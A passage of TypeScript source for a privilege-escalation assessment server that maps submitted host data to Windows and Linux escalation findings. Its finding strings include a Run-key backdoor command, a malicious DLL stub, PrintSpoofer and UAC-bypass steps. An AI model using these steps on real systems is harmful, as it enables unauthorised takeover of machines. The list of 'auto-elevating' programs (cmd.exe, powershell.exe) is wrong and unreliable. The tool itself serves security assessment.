      description: `Found registry keys containing potential credentials:\n\n${savedPasswords.map(k => `- ${k.path}: ${k.value.substring(0, 50)}...`).join("\n")}`,
      exploitationSteps: [
        "1. Extract credential values",
        "2. Attempt decryption if DPAPI protected",
        "3. Use credentials for lateral movement"
      ],
      remediation: [
        "Remove stored credentials",
        "Use Windows Credential Manager securely",
        "Implement LAPS for managed credentials"
      ].join("\n"),
      mitreId: "T1552",
      mitreTechnique: "Unsecured Credentials",
      references: []
    });
  }

  // Writable Run/RunOnce keys
  const writableRegKeys = regKeys.filter(k => 
    (k.path.toLowerCase().includes("\\run") || k.path.toLowerCase().includes("\\runonce")) &&
    (k.permissions.includes("w") || k.permissions.includes("F"))
  );

  if (writableRegKeys.length > 0) {
    findings.push({
      id: generateId(),
      title: "Writable Run/RunOnce Registry Keys",
      severity: "critical",
      cvssScore: 9.0,
      category: "Windows - Registry",
      description: `Found writable Run/RunOnce registry keys:\n\n${writableRegKeys.map(k => `- ${k.path} [${k.permissions}]`).join("\n")}`,
      exploitationSteps: [
        "1. Add payload to Run key:",
        "   reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Backdoor /t REG_SZ /d \"C:\\payload.exe\"",
        "2. Or add to RunOnce for single execution",
        "3. Payload executes on next login/reboot"
      ],
      remediation: [
        "Restrict registry key permissions",
        "Monitor Run/RunOnce key modifications",
        "Implement Application Whitelisting"
      ].join("\n"),
      mitreId: "T1547",
      mitreTechnique: "Boot or Logon Initialization Scripts: Registry Run Keys",
      references: []
    });
  }

  return findings;
}

function checkTokenImpersonation(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const tokenPrivileges = request.windowsSpecific?.tokenPrivileges || [];

  // Check for SeImpersonatePrivilege
  const hasImpersonate = tokenPrivileges.some(p => 
    p.toLowerCase().includes("seimpersonateprivilege")
  );
  const hasAssignPrimary = tokenPrivileges.some(p => 
    p.toLowerCase().includes("seassignprimarytokenprivilege")
  );

  if (hasImpersonate || hasAssignPrimary) {
    findings.push({
      id: generateId(),
      title: "Token Impersonation Privileges Available",
      severity: "critical",
      cvssScore: 9.0,
      category: "Windows - Token Impersonation",
      description: `User has token impersonation privileges:\n- SeImpersonatePrivilege: ${hasImpersonate}\n- SeAssignPrimaryTokenPrivilege: ${hasAssignPrimary}\n\nPotato family exploits may be applicable.`,
      exploitationSteps: POTATO_EXPLOITS.map(exploit => 
        `\n${exploit.name}:\n  Description: ${exploit.description}\n  Requirements: ${exploit.requirements.join(", ")}`
      ),
      remediation: [
        "Remove unnecessary token privileges",
        "Apply latest security patches",
        "Disable unnecessary COM objects",
        "Consider disabling Print Spooler if not needed"
      ].join("\n"),
      mitreId: "T1134",
      mitreTechnique: "Access Token Manipulation",
      references: [
        "https://github.com/antonioCoco/Rpotato",
        "https://github.com/BeichenDream/GodPotato",
        "https://github.com/itm4n/PrintSpoofer"
      ]
    });

    // Add individual potato technique details
    for (const potato of POTATO_EXPLOITS) {
      const meetsRequirements = potato.requirements.every(r => 
        r.includes("SeImpersonate") ? hasImpersonate :
        r.includes("SeAssignPrimary") ? hasAssignPrimary :
        r.includes("Print Spooler") ? true : // Assume present
        r.includes("DCOM") ? true : // Assume present
        r.includes("Network") ? true : // Assume present
        r.includes("Admin") ? true : // Assume present
        r.includes("Windows") ? true : // Assume present
        r.includes("COM") ? true : // Assume present
        r.includes("build") ? true : // Assume possible
        false
      );

      if (meetsRequirements) {
        findings.push({
          id: generateId(),
          title: `Potential: ${potato.name}`,
          severity: "high",
          cvssScore: potato.cvss,
          category: "Windows - Token Impersonation",
          description: `${potato.name}: ${potato.description}`,
          exploitationSteps: [
            `1. Obtain ${potato.name} exploit binary`,
            `2. Compile or download precompiled version`,
            `3. Execute exploit with appropriate parameters`,
            `4. If successful, obtain SYSTEM shell`
          ],
          remediation: "Apply relevant security patches and harden system configuration.",
          mitreId: potato.mitreId,
          mitreTechnique: "Access Token Manipulation",
          references: [`https://github.com/search?q=${potato.name.replace(/\s+/g, '+')}+privilege+escalation`]
        });
      }
    }
  }

  // PrintSpoofer specific check
  if (hasImpersonate) {
    findings.push({
      id: generateId(),
      title: "PrintSpoofer Attack Vector Available",
      severity: "high",
      cvssScore: 8.8,
      category: "Windows - Token Impersonation",
      description: "With SeImpersonatePrivilege and Print Spooler service running, PrintSpoofer can be used for SYSTEM-level privilege escalation.",
      exploitationSteps: [
        "1. Download PrintSpoofer: https://github.com/itm4n/PrintSpoofer",
        "2. Compile: cl.exe PrintSpoofer.cpp",
        "3. Execute: PrintSpoofer.exe -i -c cmd.exe",
        "4. Receive SYSTEM shell"
      ],
      remediation: [
        "Disable Print Spooler if not required:",
        "Stop-Service Spooler -Force",
        "Set-Service Spooler -StartupType Disabled",
        "Apply CVE-2021-34527 (PrintNightmare) patches"
      ].join("\n"),
      mitreId: "T1134",
      mitreTechnique: "Access Token Manipulation",
      references: [
        "https://github.com/itm4n/PrintSpoofer",
        "https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34527"
      ]
    });
  }

  return findings;
}

function checkDLLInjection(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const processes = request.processes || [];

  // Check for common vulnerable applications
  const vulnerableApps = DLL_HIJACK_TARGETS.filter(target => 
    processes.some(p => 
      p.name.toLowerCase().includes(target.application.toLowerCase()) ||
      target.application.toLowerCase().includes(p.name.toLowerCase())
    )
  );

  if (vulnerableApps.length > 0) {
    findings.push({
      id: generateId(),
      title: "DLL Hijacking Candidates Identified",
      severity: "high",
      cvssScore: 7.5,
      category: "Windows - DLL Injection",
      description: `Found ${vulnerableApps.length} applications with known DLL hijacking vectors:\n\n${vulnerableApps.map(a => `- ${a.application}: Target DLLs: ${a.dlls.join(", ")}`).join("\n")}`,
      exploitationSteps: [
        "1. Identify target application's DLL load order",
        "2. Find writable directory in DLL search path",
        "3. Create malicious DLL with payload:",
        "   #include <windows.h>",
        "   BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {",
        "     system(\"cmd.exe\");",
        "     return TRUE;",
        "   }",
        "4. Place DLL in search path before legitimate one",
        "5. Trigger application launch"
      ],
      remediation: [
        "Enable Safe DLL Search Mode (default since Vista)",
        "Use KnownDlls directory for system DLLs",
        "Sign all DLLs and enable signature enforcement",
        "Use fully qualified paths for LoadLibrary calls"
      ].join("\n"),
      mitreId: "T1574",
      mitreTechnique: "Hijack Execution Flow: DLL Search Order Hijacking",
      references: [
        "https://attack.mitre.org/techniques/T1574/001/",
        "https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order"
      ]
    });
  }

  // Unsigned DLL detection simulation
  const unsignedCandidates = processes.filter(p => 
    ["java", "python", "node", "php", "ruby"].some(lang => 
      p.name.toLowerCase().includes(lang)
    )
  );

  if (unsignedCandidates.length > 0) {
    findings.push({
      id: generateId(),
      title: "Unsigned DLL Loading Applications",
      severity: "medium",
      cvssScore: 6.0,
      category: "Windows - DLL Injection",
      description: `Found applications that commonly load unsigned DLLs:\n\n${unsignedCandidates.map(p => `- ${p.name} (PID: ${p.pid}, User: ${p.user})`).join("\n")}`,
      exploitationSteps: [
        "1. Monitor DLL loading with Process Monitor",
        "2. Identify NAME_NOT_FOUND results",
        "3. Plant malicious DLL in search path",
        "4. Trigger DLL load"
      ],
      remediation: [
        "Implement application whitelisting (AppLocker/WDAC)",
        "Monitor DLL loads with Event Tracing",
        "Keep applications updated"
      ].join("\n"),
      mitreId: "T1574",
      mitreTechnique: "Hijack Execution Flow: DLL Side-Loading",
      references: []
    });
  }

  return findings;
}

function checkUACBypass(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const winSpec = request.windowsSpecific;

  if (!winSpec?.uacLevel) {
    findings.push({
      id: generateId(),
      title: "UAC Level Unknown",
      severity: "info",
      cvssScore: 0,
      category: "Windows - UAC",
      description: "UAC level not provided. Check: reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v EnableLUA",
      exploitationSteps: [],
      remediation: "Provide UAC level for complete assessment.",
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism: Bypass UAC",
      references: []
    });
    return findings;
  }

  const uacEnabled = !winSpec.uacLevel.toLowerCase().includes("never");

  if (uacEnabled) {
    findings.push({
      id: generateId(),
      title: "UAC Bypass Techniques Available",
      severity: "high",
      cvssScore: 7.0,
      category: "Windows - UAC",
      description: "UAC is enabled. Multiple bypass techniques exist depending on white-listed applications and configuration.",
      exploitationSteps: [
        "Common UAC Bypass Vectors:",
        "",
        "1. FodHelper (White-listed):",
        "   Create registry key: HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command",
        "   Set delegateExecute to empty and Default to payload",
        "   Launch fodhelper.exe",
        "",
        "2. ComputerDefaults (White-listed):",
        "   Similar registry manipulation targeting computerdefaults.exe",
        "",
        "3. DCOM Injection:",
        "   MMC2, IEExec, or other DCOM object abuse",
        "",
        "4. Corrupted DLL/EXE:",
        "   Replace white-listed binary components",
        "",
        "5. Event Viewer (eventvwr.exe):",
        "   Hijack mscfile registration"
      ],
      remediation: [
        "Enable UAC Admin Approval Mode",
        "Keep system updated (many bypasses patched)",
        "Monitor for suspicious child processes of white-listed apps",
        "Consider third-party UAC hardening tools"
      ].join("\n"),
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism: Bypass UAC",
      references: [
        "https://github.com/hfiref0x/UACME",
        "https://attack.mitre.org/techniques/T1548/002/"
      ]
    });

    // White-listed folders check
    findings.push({
      id: generateId(),
      title: "UAC White-listed Programs",
      severity: "info",
      cvssScore: 0,
      category: "Windows - UAC",
      description: "Common UAC white-listed programs that auto-elevate:\n\n" + [
        "C:\\Windows\\System32\\cmd.exe",
        "C:\\Windows\\System32\\powershell.exe",
        "C:\\Windows\\System32\\taskmgr.exe",
        "C:\\Windows\\System32\\eventvwr.msc",
        "C:\\Windows\\System32\\compstui.dll",
        "C:\\Windows\\System32\\fodhelper.exe",
        "C:\\Windows\\System32\\computerdefaults.exe",
        "C:\\Windows\\System32\\mmc.exe",
        "C:\\Windows\\System32\\control.exe",
        "C:\\Windows\\System32\\winsat.exe"
      ].join("\n"),
      exploitationSteps: [],
      remediation: "Monitor these executables for unusual child processes.",
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism",
      references: []
    });
  }

  return findings;
}

// Main check functions
function performLinuxChecks(request: CheckRequest): Finding[] {
  return [
    ...checkKernelExploits(request),
    ...checkSUIDBinaries(request),
    ...checkCapabilities(request),
    ...checkCronJobs(request),
    ...checkFilePermissions(request),
    ...checkEnvironment(request),
    ...checkUserGroup(request)
  ];
}

function performWindowsChecks(request: CheckRequest): Finding[] {
  return [
    ...checkWindowsSystemInfo(request),
    ...checkWindowsServices(request),
    ...checkScheduledTasks(request),
    ...checkRegistry(request),
    ...checkTokenImpersonation(request),
    ...checkDLLInjection(request),
    ...checkUACBypass(request)
  ];
}

function performAllChecks(request: CheckRequest): { findings: Finding[]; summary: Record<string, number>; timestamp: string; os: string } {
  const os = request.os || "linux";
  const findings = os === "windows" ? performWindowsChecks(request) : performLinuxChecks(request);

  const summary = {
    total: findings.length,
    critical: findings.filter(f => f.severity === "critical").length,
    high: findings.filter(f => f.severity === "high").length,
    medium: findings.filter(f => f.severity === "medium").length,
    low: findings.filter(f => f.severity === "low").length,
    info: findings.filter(f => f.severity === "info").length
  };

  return {
    findings: findings.sort((a, b) => b.cvssScore - a.cvssScore),
    summary,
    timestamp: new Date().toISOString(),
    os
  };
}

// Get all known vectors
function getVectors(): Array<{ category: string; vectors: Array<{ name: string; description: string; platforms: string[]; mitreId: string }> }> {
  return [
    {
      category: "Linux - Kernel Exploits",
      vectors: KERNEL_EXPLOITS.map(e => ({
        name: e.name,
        description: e.description,
        platforms: ["Linux"],
        mitreId: e.mitreId
      }))
    },
    {
      category: "Linux - SUID/SGID",
      vectors: Object.keys(GTFOBINS).slice(0, 20).map(bin => ({
        name: `SUID ${bin}`,
        description: GTFOBINS[bin].method,
        platforms: ["Linux"],
        mitreId: "T1548"
      }))
    },
    {
      category: "Linux - Capabilities",
      vectors: DANGEROUS_CAPABILITIES.slice(0, 10).map(cap => ({
        name: cap.cap,
        description: cap.description,
        platforms: ["Linux"],
        mitreId: "T1548"
      }))
    },
    {
      category: "Windows - Token Impersonation",
      vectors: POTATO_EXPLOITS.map(p => ({
        name: p.name,
        description: p.description,
        platforms: ["Windows"],
        mitreId: p.mitreId
      }))
    },
    {
      category: "Windows - Known Exploits",
      vectors: WINDOWS_EXPLOITS.slice(0, 10).map(e => ({
        name: e.name,
        description: e.description,
        platforms: ["Windows"],
        mitreId: e.mitreId
      }))
    },
    {
      category: "Windows - DLL Hijacking",
      vectors: DLL_HIJACK_TARGETS.slice(0, 8).map(t => ({
        name: t.application,
        description: `Target DLLs: ${t.dlls.join(", ")}`,
        platforms: ["Windows"],
        mitreId: "T1574"
      }))
    }
  ];
}

// Request handler
async function handleRequest(req: Request): Promise<Response> {
  const url = new URL(req.url);
  const path = url.pathname;
  const method = req.method;

  try {
    // Health check
    if (method === "GET" && path === "/health") {
      return Response.json({
        status: "healthy",
        service: "priv-esc-checker",
        version: "1.0.0",
        timestamp: new Date().toISOString()
      });
    }

    // Get vectors
    if (method === "GET" && path === "/api/vectors") {
      return Response.json({
        success: true,
        vectors: getVectors(),
        totalVectors: getVectors().reduce((acc, cat) => acc + cat.vectors.length, 0)
      });
    }

    // Main check endpoint
    if (method === "POST" && path === "/api/check") {
      const body = await req.json() as CheckRequest;
      const result = performAllChecks(body);
      return Response.json({ success: true, ...result });
    }

    // Linux-specific checks
    if (method === "POST" && path === "/api/linux") {
      const body = await req.json() as CheckRequest;
      const result = performAllChecks({ ...body, os: "linux" });
      return Response.json({ success: true, ...result });
    }

    // Windows-specific checks
    if (method === "POST" && path === "/api/windows") {
      const body = await req.json() as CheckRequest;
      const result = performAllChecks({ ...body, os: "windows" });
      return Response.json({ success: true, ...result });
    }

    // 404 for unknown routes
    return Response.json(
      { error: "Not Found", message: "Endpoint not found", availableEndpoints: ["/health", "/api/check", "/api/linux", "/api/windows", "/api/vectors"] },
      { status: 404 }
    );

  } catch (error) {
    console.error("Error handling request:", error);
    return Response.json(
      { error: "Internal Server Error", message: error instanceof Error ? error.message : "Unknown error" },
      { status: 500 }
    );
  }
}

// Start server
console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║       PRIVILEGE ESCALATION CHECKER v1.0.0                     ║
║       Post-Exploitation Assessment Tool                       ║
║                                                               ║
║       ⚠️  FOR AUTHORIZED PENETRATION TESTING ONLY ⚠️           ║
║                                                               ║
║       Port: 3073                                              ║
║       Endpoints:                                              ║
║         POST /api/check   - Full privilege escalation check   ║
║         POST /api/linux  - Linux-specific checks              ║
║         POST /api/windows - Windows-specific checks           ║
║         GET  /api/vectors - List known escalation vectors     ║
║         GET  /health      - Health check                      ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

serve({
  port: 3073,
  fetch: handleRequest
});

console.log("[INFO] Privilege Escalation Checker started on port 3073");
